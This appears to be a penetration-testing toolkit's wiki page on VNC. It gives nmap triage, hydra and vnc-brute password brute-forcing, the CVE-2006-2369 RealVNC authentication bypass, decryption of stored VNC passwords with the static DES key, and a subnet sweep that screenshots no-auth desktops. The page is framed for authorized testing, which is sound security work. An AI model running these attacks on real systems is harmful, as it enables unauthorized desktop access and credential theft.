---
service: vnc
title: VNC
ports: 5900-5906, 5800-5806
aliases: rfb, vncserver, tightvnc, realvnc, tigervnc
---

# VNC — quick wins

**When you see it:** 5900/tcp open (RFB protocol banner) — `vnc-info`'s reported security
types tell you what auth is offered. Semantic check: **security type 1** = no auth (an
interactive desktop with zero credentials); the literal string `Authentication: None` is
one way the NSE output spells that, but evaluate the full list of offered methods rather
than grepping for one phrase — RFB 3.7/3.8 negotiate and may advertise several.

> Authorized testing only. `enum-vnc.sh` itself is read-only and makes **no** password
> attempts or automatic viewer connections ([enum-vnc.sh L4-5](../aranumtoolkit/network/enum-vnc.sh)).
> The Hydra / `vnc-brute` / `realvnc-auth-bypass` follow-ups below are **active**
> authentication attempts (or auth bypasses); they require explicit written authorization
> and a check of lockout policy. Any keyboard/mouse input on a connected desktop is a
> write action regardless of how auth was reached.

### After aranum runs — read the artefacts first
Decision gate before any follow-up probe:
1. Open `$OUT/nmap-vnc.nmap` — the full NSE result (`vnc-info`, `vnc-title`,
   `realvnc-auth-bypass`) for every port the dispatcher covered.
2. If `$OUT/_realvnc_bypass.txt` exists, CVE-2006-2369 was detected — **obtain explicit
   authorization before connecting**; the bypass gives an uncredentialed desktop.
3. Read `$OUT/<ip>/banner_<port>.txt` for the raw RFB banner on any port the Nmap pass
   did not touch (see the port-coverage caveat below).
4. Branch: no-auth path → screenshot before any interaction; bypass confirmed → authorize
   then validate; password-protected → check lockout policy before credential testing.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-vnc.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-vnc.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `5900-5906, 5800-5806`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `nmap`

### Phase catalog

- **1 / discovery** — VNC handshake check
- **2 / enumeration** — Authentication state checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nmap -sV --script vnc-info,realvnc-auth-bypass,vnc-title -p 5900-5906 H
# vnc-info: shows RFB version + offered security types (security type 1 = no auth)
# realvnc-auth-bypass: probes CVE-2006-2369
# vnc-title: grabs the desktop window title (OS/hostname hint)
```

> **Dispatcher port coverage caveat.** `enum-vnc.sh`'s Nmap pass is **fixed** to
> 5800, 5900, 5901, 5902 ([enum-vnc.sh L17](../aranumtoolkit/network/enum-vnc.sh)); other
> ports supplied with `--port` receive only the raw `nc` banner probe. If your target
> exposes VNC on 5903–5906 or 5801–5806 (TightVNC/noVNC multi-display), rerun
> `vnc-info,vnc-title,realvnc-auth-bypass` manually against those ports — the dispatcher
> did not score them for auth type or CVE-2006-2369.

## Quick wins

### No-auth — connect and screenshot immediately
```sh
vncviewer H::5900                                  # interactive session, no password
vncsnapshot -allowblank H:0 recon.jpg             # headless screenshot, no password
```
*Why:* when the server offers security type 1 (no auth), any client can connect.
`vnc-info` lists all offered security types — type 1 in the list is the signal, regardless
of how the NSE output spells it in a given nmap version.

### Brute-force weak password (VNC auth, type 2)
```sh
hydra -P /usr/share/wordlists/rockyou.txt vnc://H
nmap -p 5900 --script vnc-brute --script-args passdb=/usr/share/wordlists/rockyou.txt H
```
*Why:* VNC Authentication (security type 2) uses a 16-byte random challenge encrypted with
DES, keyed by the **password itself** (padded/truncated to 8 bytes with a reversed bit
order). That's a password-derived key, not a fixed one — but many deployments leave the
default (`password`, `admin`, `1234`) or a short password hydra can recover in minutes.
(The fixed/known DES key is a different mechanism — it obfuscates *stored* password files
on disk; see "Decrypt a captured stored VNC password" below.)

### CVE-2006-2369 — RealVNC auth bypass
```sh
nmap -p 5900 --script realvnc-auth-bypass H       # confirms vulnerable
# if vulnerable: connect with any password (or blank)
vncviewer H::5900
```
*Why:* RealVNC 4.1.0–4.1.1 accepts client-requested security type `None` even when the
server only advertises `VNC Authentication` — a client can downgrade and skip the
password entirely.

### Decrypt a captured stored VNC password
```sh
# password file locations: ~/.vnc/passwd (Linux), C:\Users\USER\.vnc\passwd (Windows)
# retrieve the file (via another vuln / creds), then:
vncpwd passwd                                     # prints plaintext password
```
*Why:* VNC stores passwords encrypted with DES using a static key
`[0x17,0x52,0x6b,0x06,0x23,0x4e,0x58,0x07]`; `vncpwd` (or a short Python snippet)
reverses it instantly.

### Headless screenshot sweep (no-auth hosts across subnet)
```sh
# Parse hosts whose vnc-info advertises security type 1 — don't rely on one literal spelling.
nmap -sV -p 5900 --script vnc-info H/24 -oN vnc-sweep.nmap
awk '/^Nmap scan report/{h=$NF} /vnc-info:/,/^[^|]/ {if ($0 ~ /None|Type:[[:space:]]*1\b/) print h}' vnc-sweep.nmap | sort -u
vncsnapshot -allowblank VULN_HOST:0 VULN_HOST.jpg
```
*Why:* `vnc-info` exposes offered security types in its multi-line output; filter on
security type 1 (which NSE labels variously — `None`, `Type: 1`) to find every
no-auth VNC on the segment, then combine with `vncsnapshot` for a quick recon summary.

## aranum helpers
- `aranumtoolkit/network/enum-vnc.sh` — dispatcher that produced this finding (version
  probe, auth-type detection, CVE-2006-2369 check, title grab).

## Gotchas
- RFB 3.3 only offers one security type (chosen by the server); `None` there is genuinely
  no auth. RFB 3.7/3.8 negotiate — look at the full list, not just the first entry.
- `Too many authentication failures` — VNC daemons lock out after 3–5 failures by default;
  throttle hydra with `-t 1` and check lockout policy first.
- Web-based access on 5800/5801 (Java applet or noVNC) often shares the same auth setting —
  test both ports.
- `vncpwd` requires the raw 8-byte binary passwd file; base64-encoded versions from Windows
  registry exports need decoding first.
- CVE-2006-2369 only affects RealVNC 4.1.0–4.1.1; TightVNC, TigerVNC, and later RealVNC
  builds are not affected.

## Sources
- HackTricks `pentesting-vnc`; Hackviser VNC pentesting; Nmap NSE `realvnc-auth-bypass`;
  NVD CVE-2006-2369; Exploit-DB 36932 (RealVNC 4.1.0/4.1.1 auth bypass);
  HackingArticles VNC penetration testing.

<!-- rev10:capabilities:start -->
<!-- synced from enum-vnc.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`
- `--timeout`

### External tools used

`nc`, `nmap`

### CVEs / KB references

- [CVE-2006-2369](https://nvd.nist.gov/vuln/detail/CVE-2006-2369)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-vnc.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `consol/debian-xfce-vnc:latest`

**Wire-protocol surface:** consol/debian-xfce-vnc serves TightVNC on 5901/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `3.47s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

